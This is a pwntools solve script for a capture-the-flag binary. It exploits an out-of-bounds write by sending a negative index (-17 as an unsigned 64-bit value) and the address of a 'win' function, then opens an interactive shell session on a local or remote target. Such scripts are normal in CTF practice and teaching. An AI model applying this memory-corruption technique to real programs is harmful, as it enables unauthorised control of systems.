from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall"
exe = context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]), ssl=True, sni=sys.argv[1])
    return process(_path)

chall = conn()

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    context.log_level = 'debug'
    _sendline(b'Index: ', str(-17 & 0xffffffffffffffff).encode())
    _sendline(b'Value: ', str(exe.sym['win']))
    check()

if __name__ == "__main__":
    main()
